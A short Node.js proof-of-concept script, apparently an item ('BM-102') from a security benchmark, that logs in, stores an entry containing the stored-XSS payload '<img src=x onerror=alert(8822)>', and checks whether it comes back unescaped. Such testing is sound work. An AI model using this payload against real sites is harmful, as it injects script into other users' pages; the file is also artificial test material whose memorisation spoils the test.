'use strict';

const poc = require('./lib/common');

// BM-102: stored XSS in the entry view.
poc.run(async function () {
  const token = await poc.login('alice');
  const payload = '<img src=x onerror=alert(8822)>';
  const created = await poc.request('POST', '/entries', { headers: poc.bearer(token), body: { title: 't', body: payload } });
  const id = JSON.parse(created.body).id;
  const res = await poc.request('GET', '/entries/' + id);
  poc.finish(res.body.includes(payload), 'status ' + res.status + ', stored body ' + (res.body.includes(payload) ? 'rendered unescaped' : 'escaped'));
});
